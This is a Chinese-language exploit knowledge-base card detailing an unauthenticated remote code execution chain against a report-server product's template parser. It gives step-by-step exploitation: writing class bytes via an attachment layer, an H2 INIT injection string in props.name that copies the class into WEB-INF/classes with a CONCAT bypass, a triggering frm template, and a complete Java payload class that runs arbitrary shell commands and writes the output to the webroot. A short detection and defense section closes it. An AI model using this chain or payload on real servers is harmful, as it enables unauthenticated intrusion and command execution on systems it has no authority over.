---
id: web-java-component-reportserver-template-class-attr-newinstance-h2-class-copy-rce
title: 某报表平台模板 XML class 属性实例化链：GeneralXMLTools.readXMLable 按 class 属性 newInstance → H2 FILE_WRITE 把类字节复制进 WEB-INF/classes（CONCAT 拼 classes 绕过目录检查）→ WebappClassLoader 按需加载 → 静态块执行 RCE
type: scenario
domain: web
path: web/java/component
technique: reportserver-template-class-attr-newinstance-h2-class-copy-rce
tags:
- java
- component
- reportserver
- xml
- reflection
- newinstance
- classloader
- web-inf-classes
- h2
- file-write
- static-initializer
- auth-bypass
- rce
cve: []
severity: critical
confidence: medium
affected_versions: 引擎 < 11.5.16 或 wysiwyg 大屏插件 < 4.15.0（原文：漏洞版本 11.5.15 + 插件 4.13.0；修复需引擎 11.5.16 与插件 4.15.0 同时升级）
status: draft
created: '2026-12-25'
updated: '2026-12-25'
url: /docs/web/java/component/web-java-component-reportserver-template-class-attr-newinstance-h2-class-copy-rce/
draft: false
kb_aliases:
- 模板 XML class 属性实例化
- GeneralXMLTools readXMLable
- readXMLable newInstance
- Layout class V
- 模板类实例化出口
- H2 FILE_WRITE 复制 class
- CONCAT 拼 classes
- WebappClassLoader 按需加载
- 静态初始化块 RCE
- FILE_READ FILE_WRITE 复制类
---

## 一句话结论

模板解析器 `GeneralXMLTools.readXMLable` 遇到带 `class` 属性的节点会 `getAttrAsClass(...).newInstance()`：模板里只要出现 `<Layout class="V"/>` 且 `WEB-INF/classes` 下有 `V.class`，解析时即加载并实例化 V，静态初始化块执行。非 H2 的写入口全被挡住（附件/实体后缀白名单 + 禁 `classes` 目录 + V1 文件名写死 + 资源中心后缀/目录白名单），于是借 H2 `FILE_WRITE` 做一次复制：先用附件层把类字节与命令写到 `WEB-INF/logs/`，再 `CALL FILE_WRITE(FILE_READ('…/logs/v.txt'), CONCAT('…/WEB-INF/cl','asses/V.class'))` 把类文件落到 classes（`CONCAT` 拼出 `classes` 躲开导入器名字检查），最后上传带 `class` 属性的 frm 模板并 apply 触发。不写 JSP、不改 web.xml、不依赖重载，约 3–5 秒；重启后类文件仍在磁盘，重复执行只需再触发一次模板解析。

## 原理

- **实例化机制**：`GeneralXMLTools.readXMLable`（`com.fr.general.xml`）：`if (reader.getAttrAsString("class", null) != null) { xMLable = (XMLable) reader.getAttrAsClass(...).newInstance(); xMLableReader.readXMLObject(...); } catch (Exception e) { /* 只打一条 warn */ }`。模板里的 `Layout`、`Container` 节点都走这条路径；类型转换失败被 catch 吞掉，只留一条 warn——类的静态初始化块与构造函数在此之前已经执行。
- **类加载路径**：Tomcat 的 `WebappClassLoader` 对 `WEB-INF/classes` 下的新增类按需加载（`findClassInternal` → `getClassLoaderResource` → `exists()` → 读字节）；解析模板时类文件已就位，类名第一次被引用即加载与初始化。不写 JSP、不改 web.xml，不依赖任何重载；重启后类文件仍留在磁盘，重复执行只需再触发一次模板解析。
- **为什么复制那一步必须用 H2**：附件有后缀白名单（`.class` 不在白名单且可能命中黑名单）与禁 `classes` 目录；实体导入共用同一套路径检查（写 `classes` 目录日志报 `Special char prohibit!`）；V1 导入文件名写死；资源中心禁 `.class/.java/.jsp/.jar`、拒 `..`、目标目录白名单。于是链路拆成三步，H2 只做一次复制。
- **三步链**：
  1. **落地**：附件层（`AttachmentLayer.json`）把 `logs/v.txt`（= `V.class` 字节）与 `logs/c.txt`（首行一次性 tag + 第二行起为命令）写到 `WEB-INF/logs/`；
  2. **就位**：`props.name` 注入 `;INIT=CALL FILE_WRITE(FILE_READ('…/WEB-INF/logs/v.txt'), CONCAT('…/WEB-INF/cl','asses/V.class'))--`——`FILE_READ` 读回类字节，`FILE_WRITE` 写到 `classes/V.class`；路径里的 `classes` 用 `CONCAT` 拼出，躲开导入器的目录名检查；
  3. **触发**：上传 frm 模板（实体 XML：`<Form class="com.fr.form.main.Form"><Layout class="V"/></Form>`）并 apply；解析阶段实例化 V → 静态块执行。
- **载荷类 V**：`static { go(); skipNext = true; }`，构造函数在 `skipNext` 为假时再调用 `go()`（防重复）。`go()` 从自身 `CodeSource` 定位 `WEB-INF`，读 `WEB-INF/logs/c.txt`：首行为一次性 tag，其余为命令；`os.name` 含 win 用 `cmd /c`，否则 `/bin/sh -c`；`redirectErrorStream(true)`，输出连同 tag 写 `webroot/vout.txt`；异常写 `verr.txt`。
- **applySuccess=false 属预期**：类在解析阶段已被实例化，导入器随后在 `CPTInnerImporter.isMainEntityV1` 找主实体映射时碰到空指针——错误发生在写文件与解析之后，不回滚，也不影响执行。
- **证据口径**：本卡链条来自公开复现记录（实测输出含 `PWN-CLASS-LOAD`、uid=0、约 3 秒），原文作者本机只在修复版上反转三处拦截后验证了出口 A（数据连接层），附件层与类实例化出口未在本机复跑。
- **修复**：同出口 A（引擎 11.5.16 + 插件 4.15.0）。

## 触发条件

- 同出口 A 的入口条件（大屏插件 < 4.15.0 / 引擎 < 11.5.16、`/view/duchamp/**` 匿名可达）。
- 应用进程可写 `WEB-INF`（附件层落 logs）且 H2 INIT 可用（连接 `USER=sa`）。
- 模板解析路径可被导入的 frm 实体触发（复用包实体导入 + apply 即可）。
- 目标 JDK 能加载 Java 8 编译的载荷类（原文载荷为 Java 8 编译）。

## 利用步骤

1. 编译载荷类 `V.class`（Java 8），准备 `logs/c.txt`（一次性 tag + 命令）。
2. 组包 1：附件层 `logs/v.txt` = V.class 字节、`logs/c.txt`；未授权 upload + apply → 两文件落到 `WEB-INF/logs/`。
3. 组包 2：`props.name` 注入 `x;INIT=CALL FILE_WRITE(FILE_READ('…/WEB-INF/logs/v.txt'), CONCAT('…/WEB-INF/cl','asses/V.class'))--`；upload + apply → H2 复制出 `WEB-INF/classes/V.class`。
4. 组包 3：frm 实体 XML 含 `<Layout class="V"/>`；upload + apply → 解析实例化 V → 静态块执行（该步 apply 返回 `{"applySuccess":false}` 属预期）。
5. `GET /webroot/vout.txt` 回显命令输出（首行为一次性 tag）。

## PoC

```java
// V.java —— Java 8 编译，落到 WEB-INF/classes/V.class
import java.io.*;
import java.nio.file.*;

public class V {
    private static void go() {
        File classes = null;
        try {
            classes = new File(V.class.getProtectionDomain().getCodeSource().getLocation().toURI());
            File webinf = classes.getParentFile();
            String spec = new String(Files.readAllBytes(new File(webinf, "logs/c.txt").toPath()), "UTF-8");
            int nl = spec.indexOf(10);
            String tag = nl < 0 ? "" : spec.substring(0, nl).trim();
            String cmd = nl < 0 ? spec : spec.substring(nl + 1);
            boolean win = System.getProperty("os.name", "").toLowerCase().contains("win");
            ProcessBuilder pb = new ProcessBuilder(win ? new String[]{"cmd", "/c", cmd}
                                                       : new String[]{"/bin/sh", "-c", cmd});
            pb.redirectErrorStream(true);
            Process p = pb.start();
            ByteArrayOutputStream bo = new ByteArrayOutputStream();
            byte[] b = new byte[4096];
            int n;
            InputStream in = p.getInputStream();
            while ((n = in.read(b)) > 0) bo.write(b, 0, n);
            p.waitFor();
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            out.write((tag + "\n").getBytes("UTF-8"));
            out.write(bo.toByteArray());
            Files.write(new File(webinf.getParentFile(), "vout.txt").toPath(), out.toByteArray());
        } catch (Throwable e) {
            try { if (classes != null) Files.write(
                new File(classes.getParentFile().getParentFile(), "verr.txt").toPath(),
                String.valueOf(e).getBytes("UTF-8")); } catch (Throwable ignore) {}
        }
    }
    static boolean skipNext;
    static { go(); skipNext = true; }
    public V() { if (skipNext) { skipNext = false; } else { go(); } }
}
```

```xml
<!-- 组包 3：frm 实体 XML（content/biz/e1/…），触发类实例化 -->
<Form class="com.fr.form.main.Form"><Layout class="V"/></Form>
```

```text
# 组包 2：props.name 注入（H2 复制类文件）
x;INIT=CALL FILE_WRITE(FILE_READ('/usr/local/tomcat/webapps/webroot/WEB-INF/logs/v.txt'),
  CONCAT('/usr/local/tomcat/webapps/webroot/WEB-INF/cl','asses/V.class'))--

# 请求节奏（全程无 Cookie / Token）：
# 1a/1b upload+apply 落 logs/v.txt + logs/c.txt
# 2a/2b upload+apply H2 复制出 classes/V.class
# 3a/3b upload+apply frm 模板 → apply 返回 {"applySuccess":false}（预期）
# 4     GET /webroot/vout.txt → 回显
```

## 变体与关联

- **与出口 A 共用 H2 INIT 与鉴权绕过**：见 [[web-java-component-reportserver-reuse-pack-tplpath-empty-h2-init-filewrite-jsp-rce]]、[[web-java-component-h2-init-call-file-write-arbitrary-write-hex-chunk]]。
- **与出口 B 共用附件层落盘**：附件层把类字节先写到 `WEB-INF/logs/`（白名单后缀 `.txt`），见 [[web-java-component-reportserver-reuse-attachment-webxml-jspinit-reload-rce]]。
- **同类「模板/XML class 属性反射实例化」**：`GeneralXMLTools.readXMLable` 是产品自带的 XML→对象反序列化机制；关联 [[web-java-component-tomcat-webxml-overwrite-jsp-file-webshell]]（另一条 web.xml/JSP 路线）。
- **不依赖重载**：类加载器的按需加载意味着重启后仍可重复触发；清理必须删类文件。
- **资源中心是另一条被封死的路线**：`/view/duchamp/resource/**` 禁 `.class/.java/.jsp/.jar`、拒 `..`、目录白名单，故出口 C 必须借 H2 复制。

## 检测与防御

- 主机侧：`WEB-INF/classes` 下出现业务方不认识的类文件（尤其无源文件对应）；`WEB-INF/logs` 下出现二进制内容与 `c.txt`；`webroot/vout.txt`/`verr.txt`。
- 网络侧：同源 IP 出现 3 组 upload/apply 成对请求 + 1 次 GET 静态 txt；`props` 含 `FILE_READ`/`FILE_WRITE`/`CONCAT`/`INIT=`。
- 日志：`The connection has been intercepted.` 与同窗口 INIT/CALL/FILE_WRITE；`Special char prohibit!`（实体导入写 classes 被拒）。
- 防御：升级；禁止 `props.name` 进入 JDBC URL；对 `WEB-INF/classes` 做完整性校验与新增告警；清理落盘类文件后重启复核。
